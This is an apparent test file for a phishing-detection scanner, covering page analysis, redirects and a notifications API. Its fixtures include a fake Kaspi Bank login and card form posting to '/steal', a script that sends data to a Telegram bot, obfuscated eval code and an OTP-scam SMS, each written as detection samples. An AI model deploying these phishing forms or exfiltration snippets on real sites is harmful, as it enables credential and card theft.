"""Website scanner page analysis (no network: SafeNet is stubbed) and the notifications API."""

from __future__ import annotations

import types
from typing import Any

from app.risk.engine import Analysis
from app.scanners import intel
from app.scanners import url_scanner as us
from app.scanners import website_scanner as ws
from app.scanners.page_inspector import decode
from app.scanners.safenet import BlockedTarget, SafeResponse
from app.scanners.textutil import evaluate_links
from tests.conftest import make_admin, register

PHISH_HTML = b"""<!doctype html><html><head><title>Kaspi Bank - Login</title><script></script></head>
<body><form action="/steal" method="POST"><input type="password" name="pw">
<input name="card_number" autocomplete="cc-number"><input name="cvv"></form><iframe></iframe></body></html>"""


def _codes(a: Analysis) -> set[str]:
    return {f.code for f in a.findings}


def test_analyze_page_flags_lookalike_login_and_card_form():
    a = Analysis()
    chain = [
        {"url": "http://short.example.org/x", "status": 302},
        {"url": "http://kaspi-login.top/", "status": 200},
    ]
    ws.analyze_page(
        a,
        "http://kaspi-login.top/",
        200,
        {"content-type": "text/html; charset=utf-8"},
        PHISH_HTML,
        chain,
        None,
        True,
    )
    codes = _codes(a)
    assert {
        "web_redirect_offdomain",
        "web_missing_security_headers",
        "web_brand_title_mismatch",
        "web_password_form_http",
        "web_password_form_lookalike",
        "web_card_form",
    } <= codes
    page = a.artifacts["page"]
    assert page["forms"] == 1 and page["password_inputs"] == 1 and page["card_inputs"] >= 1
    assert page["scripts"] == 1 and page["iframes"] == 1 and page["title"].startswith("Kaspi")
    assert a.artifacts["http"]["redirects"] == 1


def test_analyze_page_non_html_and_bad_charset():
    a = Analysis()
    ws.analyze_page(
        a, "https://example.com/f.pdf", 200, {"content-type": "application/pdf"}, b"%PDF-1.7", [], None, False
    )
    assert a.artifacts["content_type"] == "application/pdf" and "page" not in a.artifacts

    b = Analysis()
    headers = {h: "x" for h in ws.SECURITY_HEADERS} | {"content-type": "text/html; charset=no-such-codec"}
    ws.analyze_page(
        b, "https://example.com/", 200, headers, b"<html><title>Hello</title></html>", [], None, False
    )
    assert b.artifacts["page"]["title"] == "Hello" and not _codes(b)


def _online(monkeypatch, pages: dict[str, Any], *, listed: set[str] | None = None) -> list[str]:
    """Network on, but every outside call is stubbed. `pages` maps an address to a response or an exception."""
    calls: list[str] = []

    async def fake_get(url: str, **_: Any) -> SafeResponse:
        calls.append(url)
        got = pages[url]
        if isinstance(got, Exception):
            raise got
        return got

    async def no_network(p, a, official):
        if official:
            a.add("official_domain", 1.0, source="registry", brand=official["name"])

    async def filters(host: str) -> list[dict[str, Any]]:
        return [{"name": "quad9", "status": "ok", "listed": host in (listed or set())}]

    monkeypatch.setattr(us, "safe_get", fake_get)
    monkeypatch.setattr(us, "_network", no_network)
    monkeypatch.setattr(intel, "dns_filters", filters)
    on = types.SimpleNamespace(scan_network_enabled=True)
    monkeypatch.setattr(us, "get_settings", lambda: on)
    monkeypatch.setattr(ws, "get_settings", lambda: on)
    return calls


def _page(
    url: str, body: str | bytes = "<html></html>", chain: list[str] | None = None, **headers: str
) -> SafeResponse:
    raw = body.encode() if isinstance(body, str) else body
    hdr = {h: "x" for h in ws.SECURITY_HEADERS} | {"content-type": "text/html"}
    hdr |= {k.replace("_", "-"): v for k, v in headers.items()}
    steps = [{"url": u, "status": 302} for u in (chain or [])] + [
        {"url": url, "status": 200, "ip": "93.184.216.34"}
    ]
    return SafeResponse(url=url, status=200, headers=hdr, body=raw, chain=steps)


async def test_website_is_opened_once_through_safenet(monkeypatch):
    calls = _online(monkeypatch, {"https://kaspi-login.top": _page("https://kaspi-login.top", PHISH_HTML)})
    a = await ws.analyze_website("kaspi-login.top")  # no scheme: https is tried first
    assert calls == ["https://kaspi-login.top"]
    assert "website_passive_only" in a.limitations and "page_content_not_fetched" not in a.limitations
    assert any(s["name"] == "http_fetch" and s["status"] == "ok" for s in a.data_sources)
    assert {"web_brand_title_mismatch", "web_data_combo"} <= _codes(a)
    assert a.artifacts["http"]["ip"] == "93.184.216.34"


async def test_website_falls_back_to_http(monkeypatch):
    pages = {
        "https://shop.example.com": OSError("refused"),
        "http://shop.example.com": _page("http://shop.example.com"),
    }
    calls = _online(monkeypatch, pages)
    await ws.analyze_website("shop.example.com")
    assert calls == list(pages)


async def test_website_blocked_target_and_network_errors(monkeypatch):
    url = "https://kaspi-login.top/"
    _online(monkeypatch, {url: BlockedTarget("private_ip")})
    a = await ws.analyze_website(url)
    assert "website_unreachable" in a.limitations
    assert any(s.get("detail") == "blocked: private_ip" for s in a.data_sources)
    _online(monkeypatch, {url: OSError("connection reset")})
    assert "website_unreachable" in (await ws.analyze_website(url)).limitations


async def test_website_offline_and_non_http(monkeypatch):
    a = await ws.analyze_website("kaspi-login.top", network=False)
    assert {"network_checks_disabled", "page_content_not_fetched"} <= set(a.limitations)
    calls = _online(monkeypatch, {})
    b = await ws.analyze_website("ftp://kaspi-login.top")
    assert not calls and any(s["status"] == "not_applicable" for s in b.data_sources)


async def test_copy_that_forwards_to_the_bank_gets_no_trust(monkeypatch):
    end = _page("https://kaspi.kz/", chain=["https://kaspi-login.top/"])
    _online(monkeypatch, {"https://kaspi-login.top/": end})
    a = (await us.analyze_url("https://kaspi-login.top/", fetch=True))[0]
    assert "official_domain" not in _codes(a) and "web_redirect_offdomain" in _codes(a)
    assert a.artifacts["destination"]["official_brand"] == "Kaspi.kz"


async def test_short_link_is_judged_by_where_it_ends(monkeypatch):
    _online(monkeypatch, {"https://bit.ly/a": _page("https://kaspi.kz/", chain=["https://bit.ly/a"])})
    a = (await us.analyze_url("https://bit.ly/a", fetch=True))[0]
    assert "official_domain" in _codes(a)
    assert max(f.strength for f in a.findings if f.code == "url_shortener") <= 0.4
    _online(
        monkeypatch, {"https://bit.ly/a": _page("https://kaspi-login.top/", PHISH_HTML, ["https://bit.ly/a"])}
    )
    b = (await us.analyze_url("https://bit.ly/a", fetch=True))[0]
    assert "official_domain" not in _codes(b) and "web_data_combo" in _codes(b)


async def test_official_address_that_forwards_away_loses_trust(monkeypatch):
    end = _page("https://prize.top/", PHISH_HTML, ["https://kaspi.kz/r?u=1"])
    _online(monkeypatch, {"https://kaspi.kz/r?u=1": end})
    a = (await us.analyze_url("https://kaspi.kz/r?u=1", fetch=True))[0]
    assert "official_domain" not in _codes(a) and "web_brand_title_mismatch" in _codes(a)


async def test_redirect_inside_the_page_is_followed(monkeypatch):
    hop = '<html><head><meta http-equiv="refresh" content="0;url=https://kaspi-login.top/"></head></html>'
    pages = {
        "https://start.example.com/": _page("https://start.example.com/", hop),
        "https://kaspi-login.top/": _page("https://kaspi-login.top/", PHISH_HTML),
    }
    calls = _online(monkeypatch, pages)
    a = (await us.analyze_url("https://start.example.com/", fetch=True))[0]
    assert calls == list(pages)
    assert {"web_client_redirect", "web_redirect_offdomain", "web_data_combo"} <= _codes(a)
    assert a.artifacts["http"]["final_url"] == "https://kaspi-login.top/"


def _content(html: str, url: str = "https://pay-now.top/", **kw: Any) -> set[str]:
    a = Analysis()
    r = _page(url, html, **kw)
    ws.analyze_page(a, r.url, r.status, r.headers, r.body, r.chain, None, False)
    return _codes(a)


def test_page_content_rules():
    form = '<form action="{}"><input type="password"><input name="sms_code"></form>'
    assert "web_form_offdomain" in _content(form.format("https://drop.example.net/x"))
    assert "web_form_offdomain" not in _content(form.format("https://api.pay-now.top/x"))
    assert "web_otp_form" in _content(form.format("/x"))
    assert "web_exfil_bot" in _content(
        "<script>fetch('https://api.telegram.org/bot1:x/sendMessage')</script>"
    )
    assert "web_brand_assets" in _content('<img src="https://kaspi.kz/logo.png">' + form.format("/x"))
    assert "web_brand_assets" not in _content('<img src="https://kaspi.kz/logo.png">')
    assert "web_brand_in_text" in _content("kaspi, kaspi and kaspi" + form.format("/x"))
    assert "web_seed_form" in _content('<textarea placeholder="Enter your recovery phrase"></textarea>')
    assert "web_hidden_frame" in _content('<iframe src="https://bad.top/" width="0"></iframe>')
    assert "web_hidden_frame" not in _content(
        '<iframe src="https://www.googletagmanager.com/ns.html" style="display:none"></iframe>'
    )
    assert "web_program_link" in _content('<a href="/app/bank.apk">app</a>')
    assert "web_obfuscated_code" in _content("<script>eval(atob('YWxlcnQ='))</script>")
    assert "web_parked" in _content("<p>This domain is for sale. Buy this domain.</p>")


def test_ordinary_pages_stay_quiet():
    blog = "<html><title>Company news</title><p>We discard old cards.</p><form><input name='company'></form></html>"
    assert not _content(blog)
    # the brand's own site asks for its own data
    assert not _content(PHISH_HTML.decode(), "https://kaspi.kz/login")


def test_a_program_behind_a_link_is_named_and_not_opened():
    a = Analysis()
    r = _page(
        "https://pay-now.top/get", b"PK\x03\x04", content_type="application/vnd.android.package-archive"
    )
    ws.analyze_page(a, r.url, r.status, r.headers, r.body, r.chain, None, False)
    assert "web_program_download" in _codes(a) and "page" not in a.artifacts


def test_windows_1251_text_is_read():
    assert decode('<meta charset="windows-1251"><p>Привет</p>'.encode("cp1251"), "text/html").endswith(
        "Привет</p>"
    )


async def test_hosts_the_page_relies_on_are_checked(monkeypatch):
    html = '<form action="https://drop.example.net/x"><input type="password"></form>'
    _online(monkeypatch, {"https://pay.top/": _page("https://pay.top/", html)}, listed={"drop.example.net"})
    a = await ws.analyze_website("https://pay.top/")
    assert "web_loads_listed_host" in _codes(a)


async def test_links_with_a_personal_code_are_not_opened(monkeypatch):
    calls = _online(monkeypatch, {"https://shop.example.com/": _page("https://shop.example.com/")})
    a = Analysis()
    personal = "https://shop.example.com/reset?token=9f8e7d6c5b4a39281706f5e4d3c2b1a0"
    await evaluate_links([personal, "https://shop.example.com/"], a, network=True, locale="en")
    assert calls == ["https://shop.example.com/"] and "link_not_opened_personal" in a.limitations


async def test_dns_filter_needs_the_open_resolver_to_answer(monkeypatch):
    answers = {"1.1.1.2": "blocked", "1.1.1.1": "ok", "9.9.9.9": "nx", "9.9.9.10": "nx"}

    async def ask(ns: str, host: str) -> str:  # noqa: ARG001
        return answers[ns]

    monkeypatch.setattr(intel, "_ask", ask)
    monkeypatch.setattr(intel, "get_settings", lambda: types.SimpleNamespace(enable_dns_filters=True))
    res = {r["name"]: r["listed"] for r in await intel.dns_filters("gone.example")}
    assert res == {"cloudflare_security": True, "quad9": False}


OTP_SMS = "Служба безопасности Kaspi. Срочно продиктуйте код из SMS, иначе карта будет заблокирована."


async def test_notifications_list_read_and_isolation(make_client):
    a, b = make_client(), make_client()
    await register(a)
    await register(b)
    for _ in range(2):
        assert (await a.post("/api/v1/scans/message", json={"text": OTP_SMS})).status_code == 200

    body = (await a.get("/api/v1/notifications")).json()
    assert body["total"] == 2 and body["unread"] == 2
    first = body["items"][0]
    assert first["type"] == "high_risk_scan" and first["read_at"] is None

    # another user can neither see nor mark it
    assert (await b.get("/api/v1/notifications")).json()["total"] == 0
    assert (await b.post(f"/api/v1/notifications/{first['id']}/read")).status_code == 404

    r = await a.post(f"/api/v1/notifications/{first['id']}/read")
    assert r.status_code == 200 and r.json()["read_at"] is not None
    assert (await a.post(f"/api/v1/notifications/{first['id']}/read")).status_code == 200  # idempotent
    unread = (await a.get("/api/v1/notifications?unread=true")).json()
    assert unread["total"] == 1 and unread["unread"] == 1

    assert (await a.post("/api/v1/notifications/read-all")).json() == {"updated": 1}
    assert (await a.get("/api/v1/notifications")).json()["unread"] == 0
    paged = (await a.get("/api/v1/notifications?page=2&page_size=1")).json()
    assert len(paged["items"]) == 1 and paged["page"] == 2


async def test_false_positive_report_notifies_every_admin_without_message_text(make_client):
    admin1, admin2, user, sender = make_client(), make_client(), make_client(), make_client()
    a1, a2 = await register(admin1), await register(admin2)
    await register(user)
    await make_admin(a1["id"])
    await make_admin(a2["id"])

    secret = "Scan of my private chat with a bank employee looks wrong"
    for topic in ("general", "false_positive"):
        r = await sender.post(
            "/api/v1/public/contact",
            json={"name": "Ann", "email": "ann@example.com", "topic": topic, "message": secret},
        )
        assert r.status_code == 201

    for admin in (admin1, admin2):
        items = (await admin.get("/api/v1/notifications")).json()["items"]
        assert [n["type"] for n in items] == ["false_positive_report"]  # general topic: no notification
        n = items[0]
        assert n["title_key"] == "notifications.false_positive_report"
        assert n["params"]["name"] == "Ann" and len(n["params"]["ticket"]) == 8
        assert secret not in str(n) and "ann@example.com" not in str(n)

    assert (await user.get("/api/v1/notifications")).json()["items"] == []
